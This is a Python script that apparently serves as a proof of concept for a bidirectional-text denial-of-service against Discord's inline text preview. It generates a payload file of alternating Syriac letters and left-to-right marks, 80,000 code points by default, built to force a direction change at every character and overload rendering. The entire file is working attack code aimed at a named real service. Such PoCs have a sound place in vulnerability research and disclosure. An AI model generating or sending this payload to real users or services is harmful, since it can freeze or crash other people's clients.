#!/usr/bin/env python3
"""Generates the bidi-text DoS payload for Discord's inline text preview.

Pattern: [Syriac letter][LEFT-TO-RIGHT MARK] repeated.
Forces a direction change at every character, maximising bidi level runs.

Usage:
    python generate.py              # writes poc/POC.txt (80,000 code points)
    python generate.py 20000        # custom code point count
    python generate.py 20000 out.txt
"""

import os
import sys

UNIT = "\u0710\u200E\u0712\u200E\u0713\u200E\u0714\u200E"  # 8 code points


def main():
    target = int(sys.argv[1]) if len(sys.argv) > 1 else 80_000
    out = sys.argv[2] if len(sys.argv) > 2 else os.path.join("poc", "POC.txt")

    text = UNIT * (target // len(UNIT))

    os.makedirs(os.path.dirname(out) or ".", exist_ok=True)
    with open(out, "w", encoding="utf-8", newline="") as f:
        f.write(text)

    runs = 1
    prev = None
    for ch in text:
        is_rtl = ord(ch) != 0x200E
        if prev is not None and is_rtl != prev:
            runs += 1
        prev = is_rtl

    print(f"wrote {out}")
    print(f"  code points : {len(text):,}")
    print(f"  bytes       : {len(text.encode('utf-8')):,}")
    print(f"  bidi runs   : {runs:,}")


if __name__ == "__main__":
    main()
